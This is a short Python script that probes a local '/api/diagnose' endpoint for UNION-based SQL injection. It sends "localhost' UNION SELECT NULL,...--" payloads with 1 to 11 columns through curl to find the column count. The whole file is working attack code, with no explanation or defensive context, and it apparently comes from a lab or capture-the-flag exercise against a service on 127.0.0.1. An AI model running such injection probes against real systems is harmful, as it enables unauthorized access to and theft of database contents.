import subprocess
import urllib.parse

for i in range(1, 12):
    cols = ','.join(['NULL'] * i)
    target = f"localhost' UNION SELECT {cols}--"
    encoded_target = urllib.parse.quote(target, safe='')
    url = f"http://127.0.0.1:26786/api/diagnose?target={encoded_target}"
    result = subprocess.run(['curl', '-s', url], capture_output=True, text=True, timeout=5)
    print(f"Columns {i}: {result.stdout[:100]}")

